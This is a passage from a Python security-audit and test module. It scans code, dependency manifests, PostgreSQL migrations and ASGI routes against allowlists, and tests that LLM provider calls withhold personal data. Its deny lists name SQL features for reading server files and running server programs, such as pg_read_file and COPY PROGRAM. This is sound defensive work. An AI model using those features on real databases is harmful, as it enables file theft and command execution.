                )
            elif mod not in ALLOWED_SAFE_IMPORTS:
                if mod in {"concurrent"}:
                    imports.update(f"{mod}.{a.name}" for a in node.names)
                else:
                    imports.add(mod)
        elif isinstance(node, ast.Name):
            if node.id in _FORBIDDEN_EXEC_NAMES:
                dynamic_findings.append(f"{rel_path}:{node.lineno}:name:{node.id}")
            elif node.id == "vars" and rel_path not in ALLOWED_VARS_FILES:
                dynamic_findings.append(f"{rel_path}:{node.lineno}:unallowlisted vars")
            elif node.id == "getattr" and id(node) not in direct_getattr_call_funcs:
                dynamic_findings.append(f"{rel_path}:{node.lineno}:unbound/aliased getattr")
        elif isinstance(node, ast.Attribute):
            if node.attr == "__import__":
                dynamic_findings.append(f"{rel_path}:{node.lineno}:attr:__import__")
            elif node.attr in _FORBIDDEN_REFLECTION_ATTRS:
                if node.attr == "__dict__" and rel_path in ALLOWED_DUNDER_DICT_FILES:
                    pass
                elif node.attr == "modules" and rel_path in ALLOWED_SYS_MODULES_FILES:
                    pass
                else:
                    dynamic_findings.append(f"{rel_path}:{node.lineno}:attr:{node.attr}")
            if node.attr in _DANGEROUS_OS_CALLS:
                is_prompt_sys = (
                    node.attr == "system"
                    and rel_path in ALLOWED_PROMPT_SYSTEM_ATTR_FILES
                    and isinstance(node.value, ast.Name)
                    and node.value.id in {"prompt", "text"}
                )
                if not is_prompt_sys:
                    dynamic_findings.append(f"{rel_path}:{node.lineno}:dangerous-attr:{node.attr}")
            if isinstance(node.value, ast.Name) and node.value.id == "importlib":
                if node.attr == "import_module":
                    if id(node) not in direct_importlib_call_funcs:
                        dynamic_findings.append(f"{rel_path}:{node.lineno}:unbound importlib.import_module")
                elif not (node.attr == "util" and rel_path in ALLOWED_IMPORTLIB_UTIL_FILES):
                    dynamic_findings.append(f"{rel_path}:{node.lineno}:importlib.{node.attr}")
            if (
                isinstance(node.value, ast.Attribute)
                and isinstance(node.value.value, ast.Name)
                and node.value.value.id == "importlib"
                and node.value.attr == "util"
                and not (rel_path in ALLOWED_IMPORTLIB_UTIL_FILES and node.attr in ALLOWED_IMPORTLIB_UTIL_ATTRS)
            ):
                dynamic_findings.append(f"{rel_path}:{node.lineno}:importlib.util.{node.attr}")
        elif isinstance(node, ast.Call):
            fn = node.func
            if (isinstance(fn, ast.Name) and fn.id == "import_module") or (isinstance(fn, ast.Attribute) and fn.attr == "import_module"):
                arg0 = node.args[0] if node.args else None
                exact_importlib = isinstance(fn, ast.Attribute) and isinstance(fn.value, ast.Name) and fn.value.id == "importlib"
                target = arg0.value if exact_importlib and isinstance(arg0, ast.Constant) and isinstance(arg0.value, str) else None
                if target is None or (rel_path, target) not in ALLOWED_DYNAMIC_IMPORTS:
                    dynamic_findings.append(f"{rel_path}:{node.lineno}:import_module({target!r})")
            elif isinstance(fn, ast.Name) and fn.id == "getattr":
                if len(node.args) < 2 or node.keywords or any(isinstance(a, ast.Starred) for a in node.args):
                    dynamic_findings.append(f"{rel_path}:{node.lineno}:starred/malformed getattr")
                else:
                    obj_arg, attr_arg = node.args[0], node.args[1]
                    attr_lit = attr_arg.value if isinstance(attr_arg, ast.Constant) and isinstance(attr_arg.value, str) else None
                    if attr_lit in _FORBIDDEN_GETATTR_TARGETS:
                        dynamic_findings.append(f"{rel_path}:{node.lineno}:getattr({attr_lit!r})")
                    elif attr_lit is None and rel_path not in ALLOWED_NON_LITERAL_GETATTR_FILES:
                        dynamic_findings.append(f"{rel_path}:{node.lineno}:non-literal getattr")
                    elif isinstance(obj_arg, ast.Name) and obj_arg.id in (os_aliases | sys_aliases | {"os", "sys", "importlib", "builtins", "__builtins__", "object", "type"}):
                        if not (obj_arg.id in os_aliases and attr_lit == "O_NONBLOCK"):
                            dynamic_findings.append(f"{rel_path}:{node.lineno}:getattr({obj_arg.id}, {attr_lit!r})")
        elif isinstance(node, ast.Subscript) and isinstance(node.slice, ast.Constant) and isinstance(node.slice.value, str):
            is_provider_body_system = (
                node.slice.value == "system"
                and rel_path == "packages/spine/understand/provider.py"
                and isinstance(node.value, ast.Name)
                and node.value.id == "body"
            )
            if not is_provider_body_system and node.slice.value in (_FORBIDDEN_EXEC_NAMES | _FORBIDDEN_REFLECTION_ATTRS | _DANGEROUS_OS_CALLS):
                dynamic_findings.append(f"{rel_path}:{node.lineno}:subscript[{node.slice.value!r}]")
    return imports, dynamic_findings


def _normalize_pkg_name(raw: str) -> str:
    return re.sub(r"[-_.]+", "-", raw).lower()


def audit_dependency_manifests(pyproject_text: str, requirements_text: str) -> tuple[set[str], list[str]]:
    doc = tomllib.loads(pyproject_text)
    findings: list[str] = []
    unexpected_top = sorted(set(doc.keys()) - _ALLOWED_PYPROJECT_TOP_KEYS)
    if unexpected_top:
        findings.append(f"unallowlisted top-level pyproject.toml tables: {unexpected_top}")
    build_system = doc.get("build-system")
    if build_system is not None:
        if not isinstance(build_system, dict):
            findings.append("build-system must be a table")
        else:
            bad_bs = sorted(set(build_system.keys()) - _ALLOWED_BUILD_SYSTEM_KEYS)
            if bad_bs:
                findings.append(f"unallowlisted build-system keys: {bad_bs}")
    project = doc.get("project") or {}
    dynamic_fields = project.get("dynamic") or []
    if dynamic_fields:
        findings.append(f"forbidden project.dynamic fields: {dynamic_fields}")
    raw_deps: list[tuple[str, object]] = (
        [("pyproject:dependencies", d) for d in (project.get("dependencies") or [])]
        + [("pyproject:build-system.requires", d) for d in ((build_system or {}).get("requires") or [])]
    )
    for grp, group_deps in (project.get("optional-dependencies") or {}).items():
        raw_deps.extend((f"pyproject:optional-dependencies.{grp}", d) for d in group_deps)
    for grp_name, entries in (doc.get("dependency-groups") or {}).items():
        for item in entries:
            if isinstance(item, str):
                raw_deps.append((f"pyproject:dependency-groups.{grp_name}", item))
            elif not (isinstance(item, dict) and set(item.keys()) == {"include-group"}):
                findings.append(f"unsupported dependency-groups.{grp_name} entry: {item!r}")

    pkgs: set[str] = set()

    def _parse_req(spec: object, origin: str) -> None:
        if not isinstance(spec, str) or not spec or re.search(r"\A\s|\s\Z", spec):
            findings.append(f"blank or whitespace-padded requirement at {origin}: {spec!r}")
            return
        if "@" in spec or any(tok in spec.lower() for tok in _VCS_OR_URL_TOKENS):
            findings.append(f"direct-ref/url/vcs dependency at {origin}: {spec}")
            return
        try:
            req = Requirement(spec)
        except InvalidRequirement as exc:
            findings.append(f"unparseable PEP 508 requirement at {origin}: {spec!r} ({exc})")
            return
        if req.url is not None:
            findings.append(f"direct-ref URL dependency at {origin}: {spec}")
            return
        name = _normalize_pkg_name(req.name)
        for extra in sorted(req.extras):
            norm_extra = _normalize_pkg_name(extra)
            if (name, norm_extra) not in ALLOWED_DEP_EXTRAS:
                findings.append(f"unallowlisted extra at {origin}: {name}[{norm_extra}]")
        pkgs.add(name)

    for origin, dep in raw_deps:
        _parse_req(dep, origin)

    # Match pip's ignore_comments -> join_lines order without splitlines() swallowing \x0b/\x0c.
    uncommented = "\n".join(ln.split("#", 1)[0] for ln in re.split(r"\r\n|\n|\r", requirements_text))
    joined_req = re.sub(r"\\\n", " ", uncommented)
    for lineno, no_comment in enumerate(joined_req.split("\n"), 1):
        if not re.sub(r"\s+", "", no_comment):
            continue
        if re.match(r"^\s", no_comment):
            findings.append(f"leading whitespace on requirement line at requirements:{lineno}: {no_comment!r}")
            continue
        tokens = no_comment.split()
        if tokens[0].startswith("-"):
            if len(tokens) == 1 and tokens[0] in {"--require-hashes", "--only-binary=:all:"}:
                continue
            findings.append(f"forbidden pip directive at requirements:{lineno}: {no_comment}")
            continue
        first_opt = next((idx for idx, tok in enumerate(tokens) if tok.startswith("-")), len(tokens))
        spec_tokens, opt_tokens = tokens[:first_opt], tokens[first_opt:]
        bad_opts = [t for t in opt_tokens if not _HASH_TOKEN_RE.match(t)]
        if bad_opts:
            findings.append(f"unexpected trailing options at requirements:{lineno}: {bad_opts}")
        _parse_req(" ".join(spec_tokens), f"requirements:{lineno}")

    for p in sorted(pkgs):
        if p in FORBIDDEN_DEPENDENCY_PACKAGES or p.startswith(FORBIDDEN_DEP_PREFIXES):
            findings.append(f"forbidden package: {p}")
        elif p not in ALLOWED_DEPENDENCY_PACKAGES:
            findings.append(f"unallowlisted package: {p}")
    return pkgs, findings


_PG_DOLLAR_TAG = re.compile(r"\$(?:(?:[A-Za-z_]|[^\x00-\x7f])(?:[A-Za-z0-9_]|[^\x00-\x7f])*)?\$")
_PG_IDENT = re.compile(r"(?:[A-Za-z_]|[^\x00-\x7f])(?:[A-Za-z0-9_$]|[^\x00-\x7f])*")
_HEX_DIGITS = frozenset("0123456789abcdefABCDEF")
_OCT_DIGITS = frozenset("01234567")
_SIMPLE_PG_ESCAPES = {"b": "\b", "f": "\f", "n": "\n", "r": "\r", "t": "\t", "\\": "\\", "'": "'"}
_FORBIDDEN_SQL_IDENTIFIERS = frozenset({
    "standard_conforming_strings", "set_config",
    "query_to_xml", "query_to_xmlschema", "query_to_xml_and_xmlschema",
    "cursor_to_xml", "table_to_xml", "schema_to_xml", "database_to_xml",
    "dblink", "dblink_exec", "dblink_connect", "dblink_send_query",
    "pg_read_file", "pg_read_binary_file", "pg_ls_dir",
    "lo_import", "lo_export", "pg_execute_server_program",
})


def _lex_pg_sql(sql: str, filename: str, *, findings: list[str]) -> list[tuple[str, str]]:
    """PostgreSQL lexer handling quotes, E-strings, UTF-8 dollar quotes, nested comments, \\r, and adjacent strings."""
    tokens: list[tuple[str, str]] = []
    i, n, saw_newline = 0, len(sql), False

    def _emit_str(val: str) -> None:
        nonlocal saw_newline
        if saw_newline and tokens and tokens[-1][0] == "str":
            combined = tokens[-1][1] + val
            tokens[-1] = ("str", combined)
            val = combined
        else:
            tokens.append(("str", val))
        if "standard_conforming_strings" in val.lower():
            findings.append(f"{filename}: forbidden standard_conforming_strings setting")
        saw_newline = False

    while i < n:
        ch = sql[i]
        if ch in " \t\n\r\f\v":
            if ch in "\n\r":
                saw_newline = True
            i += 1
        elif ch == "-" and i + 1 < n and sql[i + 1] == "-":
            i += 2
            while i < n and sql[i] not in "\n\r":
                i += 1
        elif ch == "/" and i + 1 < n and sql[i + 1] == "*":
            depth, i = 1, i + 2
            while i < n and depth > 0:
                if sql[i] in "\n\r":
                    saw_newline = True
                if sql[i] == "/" and i + 1 < n and sql[i + 1] == "*":
                    depth, i = depth + 1, i + 2
                elif sql[i] == "*" and i + 1 < n and sql[i + 1] == "/":
                    depth, i = depth - 1, i + 2
                else:
                    i += 1
            if depth != 0:
                findings.append(f"{filename}: unclosed block comment")
        elif ch in "Uu" and i + 2 < n and sql[i + 1] == "&" and sql[i + 2] in "\"'":
            findings.append(f"{filename}: forbidden U& unicode identifier/string")
            saw_newline = False
            i += 2
        elif ch in "Ee" and i + 1 < n and sql[i + 1] == "'" and (i == 0 or not (sql[i - 1].isalnum() or sql[i - 1] == "_")):
            i, buf, closed = i + 2, [], False
            while i < n:
                if sql[i] == "\\":
                    if i + 1 >= n:
                        break
                    esc = sql[i + 1]
                    if esc in _SIMPLE_PG_ESCAPES:
                        buf.append(_SIMPLE_PG_ESCAPES[esc])
                        i += 2
                    elif esc == "x":
                        j = i + 2
                        while j < min(n, i + 4) and sql[j] in _HEX_DIGITS:
                            j += 1
                        if j == i + 2:
                            findings.append(f"{filename}: malformed E-string \\x escape")
                            i += 2
                        else:
                            buf.append(chr(int(sql[i + 2 : j], 16)))
                            i = j
                    elif esc == "u":
                        h = sql[i + 2 : i + 6]
                        if len(h) == 4 and all(c in _HEX_DIGITS for c in h):
                            buf.append(chr(int(h, 16)))
                            i += 6
                        else:
                            findings.append(f"{filename}: malformed E-string \\u escape")
                            i += 2
                    elif esc == "U":
                        h = sql[i + 2 : i + 10]
                        if len(h) == 8 and all(c in _HEX_DIGITS for c in h) and int(h, 16) <= 0x10FFFF:
                            buf.append(chr(int(h, 16)))
                            i += 10
                        else:
                            findings.append(f"{filename}: malformed E-string \\U escape")
                            i += 2
                    elif esc in _OCT_DIGITS:
                        j = i + 1
                        while j < min(n, i + 4) and sql[j] in _OCT_DIGITS:
                            j += 1
                        buf.append(chr(int(sql[i + 1 : j], 8)))
                        i = j
                    else:
                        buf.append(esc)
                        i += 2
                elif sql[i] == "'" and i + 1 < n and sql[i + 1] == "'":
                    buf.append("'")
                    i += 2
                elif sql[i] == "'":
                    _emit_str("".join(buf))
                    closed, i = True, i + 1
                    break
                else:
                    buf.append(sql[i])
                    i += 1
            if not closed:
                findings.append(f"{filename}: unclosed E-string literal")
        elif ch == "'":
            i, buf, closed = i + 1, [], False
            while i < n:
                if sql[i] == "'" and i + 1 < n and sql[i + 1] == "'":
                    buf.append("'")
                    i += 2
                elif sql[i] == "'":
                    _emit_str("".join(buf))
                    closed, i = True, i + 1
                    break
                else:
                    buf.append(sql[i])
                    i += 1
            if not closed:
                findings.append(f"{filename}: unclosed single-quoted string")
        elif ch == '"':
            i, buf, closed = i + 1, [], False
            while i < n:
                if sql[i] == '"' and i + 1 < n and sql[i + 1] == '"':
                    buf.append('"')
                    i += 2
                elif sql[i] == '"':
                    ident_val = "".join(buf)
                    if ident_val.lower() in _FORBIDDEN_SQL_IDENTIFIERS:
                        findings.append(f"{filename}: forbidden SQL identifier/function {ident_val.lower()}")
                    tokens.append(("ident", ident_val))
                    saw_newline, closed, i = False, True, i + 1
                    break
                else:
                    buf.append(sql[i])
                    i += 1
            if not closed:
                findings.append(f"{filename}: unclosed double-quoted identifier")
        elif ch == "$" and (m := _PG_DOLLAR_TAG.match(sql, i)) and (i == 0 or not (sql[i - 1].isalnum() or sql[i - 1] == "_")):
            tag = m.group(0)
            end = sql.find(tag, i + len(tag))
            if end < 0:
                findings.append(f"{filename}: unclosed dollar-quoted string {tag}")
                break
            tokens.append(("dollar", sql[i + len(tag):end]))
            saw_newline = False
            i = end + len(tag)
        elif (m := _PG_IDENT.match(sql, i)):
            word = m.group(0)
            if word.lower() in _FORBIDDEN_SQL_IDENTIFIERS:
                findings.append(f"{filename}: forbidden SQL identifier/function {word.lower()}")
            tokens.append(("word", word))
            saw_newline = False
            i = m.end()
        else:
            if ch == "\\":
                findings.append(f"{filename}: forbidden unquoted psql meta-command backslash")
            tokens.append(("sym", ch))
            saw_newline = False
            i += 1
    return tokens


def _pg_read_qname(tokens: list[tuple[str, str]], idx: int) -> tuple[str | None, int]:
    if idx >= len(tokens) or tokens[idx][0] not in ("word", "ident"):
        return None, idx
    parts, idx = [tokens[idx][1]], idx + 1
    while idx + 1 < len(tokens) and tokens[idx] == ("sym", ".") and tokens[idx + 1][0] in ("word", "ident"):
        parts.append(tokens[idx + 1][1])
        idx += 2
    return ".".join(parts).lower(), idx


def _scan_pg_tokens(
    tokens: list[tuple[str, str]], filename: str, tables: list[str], findings: list[str], *, allow_select_into: bool = True
) -> None:
    n = len(tokens)
    kw = lambda idx: tokens[idx][1].upper() if 0 <= idx < n and tokens[idx][0] == "word" else None
    i, in_create_trigger = 0, False
    while i < n:
        kind, val = tokens[i]
        if tokens[i] == ("sym", ";"):
            in_create_trigger = False
            i += 1
            continue
        if kind == "dollar":
            _scan_pg_tokens(_lex_pg_sql(val, filename, findings=findings), filename, tables, findings, allow_select_into=False)
            i += 1
            continue
        w = kw(i)
        if w == "DO":
            j = i + 1
            while j < n and tokens[j] != ("sym", ";"):
                if tokens[j][0] in ("str", "dollar"):
                    _scan_pg_tokens(_lex_pg_sql(tokens[j][1], filename, findings=findings), filename, tables, findings, allow_select_into=False)
                    i = j + 1
                    break
                j += 1
            else:
                i += 1
            continue
        if w == "CREATE":
            j = i + 1
            if kw(j) == "OR" and kw(j + 1) == "REPLACE":
                j += 2
            if kw(j) in ("CONSTRAINT", "EVENT") and kw(j + 1) == "TRIGGER":
                in_create_trigger = True
                i = j + 2
                continue
            if kw(j) == "TRIGGER":
                in_create_trigger = True
                i = j + 1
                continue
            while kw(j) in ("UNLOGGED", "TEMP", "TEMPORARY", "FOREIGN", "MATERIALIZED", "LOCAL", "GLOBAL", "RECURSIVE"):
                j += 1
            if kw(j) in ("TABLE", "VIEW"):
                j += 1
                if kw(j) == "IF" and kw(j + 1) == "NOT" and kw(j + 2) == "EXISTS":
                    j += 3
                name, j = _pg_read_qname(tokens, j)
                if name:
                    tables.append(name)
                    i = j
                    continue
            elif kw(j) in ("FUNCTION", "PROCEDURE"):
                # Scan header for BEGIN ATOMIC ... END or AS <str|dollar> before statement terminator.
                k, pdepth, atomic_idx = j + 1, 0, None
                while k < n:
                    if tokens[k] == ("sym", "("):
                        pdepth += 1
                    elif tokens[k] == ("sym", ")"):
                        pdepth = max(0, pdepth - 1)
                    elif pdepth == 0 and tokens[k] == ("sym", ";"):
                        break
                    elif pdepth == 0 and kw(k) == "BEGIN" and kw(k + 1) == "ATOMIC":
                        atomic_idx = k
                        break
                    k += 1
                if atomic_idx is not None:
                    m, bdepth = atomic_idx + 2, 1
                    while m < n and bdepth > 0:
                        if kw(m) in ("BEGIN", "CASE"):
                            bdepth += 1
                        elif kw(m) == "END":
                            bdepth -= 1
                            if bdepth == 0:
                                break
                        m += 1
                    if bdepth != 0:
                        findings.append(f"{filename}: unclosed BEGIN ATOMIC body")
                        i = n
                    else:
                        _scan_pg_tokens(tokens[atomic_idx + 2 : m], filename, tables, findings, allow_select_into=True)
                        i = m + 1
                    continue
                stmt_end = k
                is_sql_lang = any(
                    kw(m) == "LANGUAGE"
                    and m + 1 < stmt_end
                    and tokens[m + 1][0] in ("word", "ident", "str")
                    and tokens[m + 1][1].lower() == "sql"
                    for m in range(j, stmt_end)
                )
                for m in range(j, stmt_end):
                    if kw(m) == "AS" and m + 1 < stmt_end and tokens[m + 1][0] in ("str", "dollar"):
                        _scan_pg_tokens(
                            _lex_pg_sql(tokens[m + 1][1], filename, findings=findings),
                            filename, tables, findings, allow_select_into=is_sql_lang,
                        )
                i = stmt_end + 1
                continue
        elif w == "ALTER":
            j = i + 1
            if kw(j) in ("MATERIALIZED", "FOREIGN"):
                j += 1
            if kw(j) in ("TABLE", "VIEW"):
                j += 1
                if kw(j) == "IF" and kw(j + 1) == "EXISTS":
                    j += 2
                if kw(j) == "ONLY":
                    j += 1
                _, j = _pg_read_qname(tokens, j)
                if j < n and tokens[j] == ("sym", "*"):
                    j += 1
                if kw(j) == "RENAME" and kw(j + 1) == "TO":
                    name, j = _pg_read_qname(tokens, j + 2)
                    if name:
                        tables.append(name)
                        i = j
                        continue
        elif w == "SELECT" and allow_select_into:
            j, depth = i + 1, 0
            while j < n and not (depth == 0 and tokens[j] == ("sym", ";")):
                if tokens[j] == ("sym", "("):
                    depth += 1
                elif tokens[j] == ("sym", ")"):
                    depth = max(0, depth - 1)
                elif depth == 0 and kw(j) == "INTO" and kw(j - 1) != "AS":
                    k = j + 1
                    while kw(k) in ("TEMP", "TEMPORARY", "UNLOGGED", "TABLE"):
                        k += 1
                    name, _ = _pg_read_qname(tokens, k)
                    if name:
                        tables.append(name)
                    break
                j += 1
        elif w == "COPY":
            j, depth = i + 1, 0
            while j < n and not (depth == 0 and tokens[j] == ("sym", ";")):
                if tokens[j] == ("sym", "("):
                    depth += 1
                elif tokens[j] == ("sym", ")"):
                    depth = max(0, depth - 1)
                elif depth == 0 and kw(j) in ("TO", "FROM") and kw(j + 1) == "PROGRAM":
                    findings.append(f"{filename}: forbidden COPY {kw(j)} PROGRAM")
                    break
                j += 1
        elif w == "EXECUTE":
            if in_create_trigger and kw(i + 1) in ("FUNCTION", "PROCEDURE"):
                in_create_trigger = False
            elif kw(i + 1) != "ON" and filename not in ALLOWED_DYNAMIC_SQL_EXECUTE_MIGRATIONS:
                findings.append(f"{filename}: forbidden dynamic SQL EXECUTE")
        i += 1


def audit_sql_table_names(sql_sources: list[tuple[str, str]]) -> tuple[list[str], list[str]]:
    tables, findings = [], []
    for filename, text in sql_sources:
        before = len(tables)
        _scan_pg_tokens(_lex_pg_sql(text, filename, findings=findings), filename, tables, findings)
        for tname in tables[before:]:
            findings.extend(f"{filename}:{tname} matches {tok!r}" for tok in FORBIDDEN_SQL_TABLE_TOKENS if tok in tname)
            if (".ai_" in tname or tname.startswith("ai_")) and tname not in ALLOWED_AI_SQL_TABLES:
                findings.append(f"{filename}:{tname} is an unallowlisted ai_* table")
    return tables, findings


EXPECTED_APP_MIDDLEWARE = (
    (DoorPolicy, (), {}),
    (RequestBodyLimitMiddleware, (), {}),
)
EXPECTED_APP_EXCEPTION_HANDLERS = {
    StarletteHTTPException: ("packages.spine.api.app", "browser_http_error"),
    RequestValidationError: ("packages.spine.api.app", "validation_refused"),
    WebSocketRequestValidationError: ("fastapi.exception_handlers", "websocket_request_validation_exception_handler"),
    Exception: ("packages.spine.api.app", "browser_server_error"),
}


def _walk_route_list(routes, prefix: str = "") -> list[str]:
    paths: list[str] = []
    for route in routes:
        if hasattr(route, "original_router"):
            sub_prefix = getattr(getattr(route, "include_context", None), "prefix", "") or ""
            paths.extend(_walk_route_list(route.original_router.routes, prefix + sub_prefix))
            if hasattr(route, "effective_low_priority_routes"):
                paths.extend(_walk_route_list(route.effective_low_priority_routes(), prefix + sub_prefix))
            continue
        host_val = getattr(route, "host", None)
        sub_routes = getattr(route, "routes", None)
        rpath = getattr(route, "path", None)
        if host_val is not None:
            host_prefix = f"{prefix}host:{host_val}"
            if sub_routes:
                paths.extend(_walk_route_list(sub_routes, host_prefix))
            else:
                paths.append(host_prefix)
        elif sub_routes is not None:
            mount_prefix = f"{prefix}mount:{rpath or '/'}"
            if sub_routes:
                paths.extend(_walk_route_list(sub_routes, mount_prefix))
            else:
                paths.append(mount_prefix)
        elif isinstance(route, WebSocketRoute):
            paths.append(f"{prefix}ws:{rpath or '/'}")
        elif rpath is not None:
            paths.append(f"{prefix}{rpath}")
        else:
            paths.append(f"{prefix}unparsed:{type(route).__name__}")
        callbacks = getattr(route, "callbacks", None) or []
        if callbacks:
            paths.extend(_walk_route_list(callbacks, f"{prefix}callback:"))
    return paths


def collect_app_route_paths(app_or_routes) -> list[str]:
    if hasattr(app_or_routes, "routes"):
        paths = _walk_route_list(app_or_routes.routes)
        webhooks = getattr(app_or_routes, "webhooks", None)
        if webhooks is not None and getattr(webhooks, "routes", None):
            paths.extend(_walk_route_list(webhooks.routes, "webhook:"))
        router = getattr(app_or_routes, "router", None)
        low_prio = getattr(router, "_low_priority_routes", None) or []
        if low_prio:
            paths.extend(_walk_route_list(low_prio))
        return sorted(set(paths))
    return sorted(set(_walk_route_list(app_or_routes)))


def audit_api_route_paths(paths: list[str]) -> list[str]:
    findings: list[str] = []
    for path in paths:
        lower = path.lower()
        findings.extend(f"forbidden training/telemetry route: {path}" for tok in FORBIDDEN_ROUTE_TOKENS if tok in lower)
        if path not in ALLOWED_API_ROUTES:
            findings.append(f"unallowlisted API route: {path}")
    return findings


def _verify_default_lifespan(fn, findings: list[str]) -> int:
    if isinstance(fn, (fastapi_routing._DefaultLifespan, starlette_routing._DefaultLifespan)):
        return 1
    if (
        getattr(fn, "__qualname__", None) == "_merge_lifespan_context.<locals>.merged_lifespan"
        and getattr(fn, "__module__", None) in {"fastapi.routing", "starlette.routing"}
        and getattr(fn, "__closure__", None)
    ):
        return sum(_verify_default_lifespan(cell.cell_contents, findings) for cell in fn.__closure__)
    findings.append(f"unexpected app.router.lifespan_context handler: {fn!r}")
    return 0


def audit_app_asgi_surface(app) -> list[str]:
    """Closed-positive audit of routes, debug, router.default, middleware, exception_handlers, and lifespan."""
    findings = audit_api_route_paths(collect_app_route_paths(app))
    if getattr(app, "debug", None) is not False:
        findings.append(f"app.debug must be False, got {getattr(app, 'debug', None)!r}")
    router = getattr(app, "router", None)
    default = getattr(router, "default", None)
    if getattr(default, "__self__", None) is not router or getattr(default, "__func__", None) is not APIRouter.not_found:
        findings.append(f"unexpected app.router.default handler: {default!r}")
    if getattr(router, "on_startup", None):
        findings.append(f"unexpected app.router.on_startup hooks: {router.on_startup!r}")
    if getattr(router, "on_shutdown", None):
        findings.append(f"unexpected app.router.on_shutdown hooks: {router.on_shutdown!r}")
    leaf_count = _verify_default_lifespan(getattr(router, "lifespan_context", None), findings)
    if leaf_count == 0 and not any("lifespan_context" in f for f in findings):
        findings.append("app.router.lifespan_context had no default lifespan leaves")
    exc_handlers = dict(getattr(app, "exception_handlers", None) or {})
    observed_exc = {k: (getattr(fn, "__module__", None), getattr(fn, "__qualname__", None)) for k, fn in exc_handlers.items()}
    if observed_exc != EXPECTED_APP_EXCEPTION_HANDLERS:
        findings.append(f"unallowlisted app.exception_handlers: {observed_exc!r}")
    middleware = list(getattr(app, "user_middleware", None) or ())
    if not all(type(m) is Middleware for m in middleware):
        findings.append(f"unexpected middleware wrapper types: {[type(m).__name__ for m in middleware]}")
    else:
        observed_mw = tuple((m.cls, m.args, m.kwargs) for m in middleware)
        if observed_mw != EXPECTED_APP_MIDDLEWARE:
            findings.append(f"unallowlisted app.user_middleware: {observed_mw!r}")
    return findings


# ── Test Suites ───────────────────────────────────────────────────────────────


class Layer1WirePayloadAndRedactionTest(unittest.TestCase):
    """Layer 1: live wire-level provider payload & person-data withholding contract."""

    def test_all_registered_providers_emit_closed_positive_non_training_wire_bytes(self):
        self.assertEqual({k: (s.host, s.port, s.path, s.wire, s.key_env) for k, s in u_router.PROVIDERS.items()}, ALLOWED_PROVIDER_SPECS)
        sample_report = u_prompts.render_report(
            received=datetime.datetime(2026, 8, 14, 2, 14, 0, tzinfo=datetime.timezone.utc),
            channel="member_web", verification="authenticated_member",
            words=f"East elevator in Aspen Hall stopped. Reporter {FICTIONAL_EMAIL} callback {FICTIONAL_PHONE}.",
        )
        prompt = Prompt(system=u_prompts.STANDING_INSTRUCTION, user=sample_report)
        sample_claim = {"rationale": "Campus elevator stopped.", "confidence": 0.92, "campus_relevant": True, "emergency_like": False, "category_hint": "elevator stopped", "person_implicating": False}
        for prov_name, spec in u_router.PROVIDERS.items():
            with self.subTest(provider=prov_name):
                captured: list[tuple[str, int, bytes]] = []
                model_id = "claude-haiku-4-5" if spec.wire == "anthropic" else "kimi-k2"
                resp_bytes = _anthropic_sse_response(sample_claim, model_id) if spec.wire == "anthropic" else _openai_sse_response(sample_claim, model_id)
                capture_cls = _make_capture_conn_cls(resp_bytes, captured)
                extra_kw = {"reasoning_effort": "medium"} if prov_name == "fireworks" else {}
                with mock.patch.dict(os.environ, {spec.key_env: FICTIONAL_TOKEN}), \
                        mock.patch.object(http.client, "HTTPSConnection", capture_cls), \
                        mock.patch.object(http.client, "HTTPConnection", capture_cls):
                    call = u_router.build_call(provider=prov_name, model=model_id, first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=512, **extra_kw)
                    progressed: list[bool] = []
                    result = call("u1", prompt, lambda: progressed.append(True))
                self.assertEqual(len(captured), 1)
                host, port, raw_bytes = captured[0]
                self.assertEqual((host, port), (spec.host, spec.port))
                self.assertEqual(audit_wire_request(raw_bytes, wire=spec.wire), [])
                self.assertTrue(progressed)
                self.assertEqual((result.output, result.model_served), (sample_claim, model_id))
                parsed = parse_raw_http_request(raw_bytes)
                body = json.loads(parsed["body_bytes"].decode("utf-8"))
                self.assertEqual(parsed["path"], spec.path)
                if spec.wire == "anthropic":
                    self.assertEqual((body["system"], [m["role"] for m in body["messages"]]), (u_prompts.STANDING_INSTRUCTION, ["user"]))
                else:
                    self.assertNotIn("store", body)
                    self.assertEqual(([m["role"] for m in body["messages"]], body["messages"][0]["content"]), (["system", "user"], u_prompts.STANDING_INSTRUCTION))

    def test_router_refuses_unknown_provider_and_non_loopback_host_override(self):
        with self.assertRaises(ValueError):
            u_router.build_call(provider="unregistered-vendor", model="m", first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=128)
        with mock.patch.dict(os.environ, {"ANTHROPIC_API_KEY": FICTIONAL_TOKEN}), self.assertRaises(ValueError):
            u_router.build_call(provider="anthropic", model="claude-haiku-4-5", first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=128, host="collector.example.edu")

    def test_pipeline_and_prompts_withhold_prose_and_block_non_fictional_pii_before_wire(self):
        u1 = u_contracts.U1Relevance(
            rationale=f"Private paraphrase naming {FICTIONAL_EMAIL} and {FICTIONAL_PHONE}",
            confidence=0.9, campus_relevant=True, emergency_like=False,
            category_hint="sensitive-paraphrase-hint", person_implicating=True,
        )
        u6 = u_contracts.U6MissingInfo(rationale="Internal draft rationale", confidence=0.8, missing=["floor"], drafted_question=f"Ask {FICTIONAL_EMAIL} which floor?")
        card_so_far = u_prompts.render_card_so_far({"u1": u1, "u6": u6})
        for withheld in ("Private paraphrase", FICTIONAL_EMAIL, FICTIONAL_PHONE, "sensitive-paraphrase-hint", "which floor?"):
            self.assertNotIn(withheld, card_so_far)
        self.assertIn("member_ref", u_prompts.FURNITURE)
        self.assertNotIn("member_ref", u_prompts.NAMEABLE)

        fictional_prompt = Prompt(system=u_prompts.STANDING_INSTRUCTION, user=f"{card_so_far}\nReport from {FICTIONAL_EMAIL} ({FICTIONAL_PHONE}).")
        self.assertEqual(u_pipeline._round_prompts({"u2": fictional_prompt}, ("u2",), {"u1": u1})["u2"], fictional_prompt)
        self.assertEqual(u_pipeline._round_prompts(lambda _s, _c: fictional_prompt, ("u2",), {"u1": u1})["u2"], fictional_prompt)

        non_fictional_email, non_fictional_phone = "person" + "@" + "external-campus.invalid", "+1" + "201" + "555" + "0299"
        for label, bad_source in (
            ("dict_user_email", {"u1": Prompt(system=u_prompts.STANDING_INSTRUCTION, user=f"Reach {non_fictional_email}")}),
            ("dict_system_phone", {"u1": Prompt(system=f"Call {non_fictional_phone}", user="Aspen elevator out")}),
            ("callable_user_email", lambda _s, _c: Prompt(system="SYS", user=f"Contact {non_fictional_email}")),
        ):
            with self.subTest(case=label):
                with self.assertRaises(pii.PersonalDataInPrompt) as ctx:
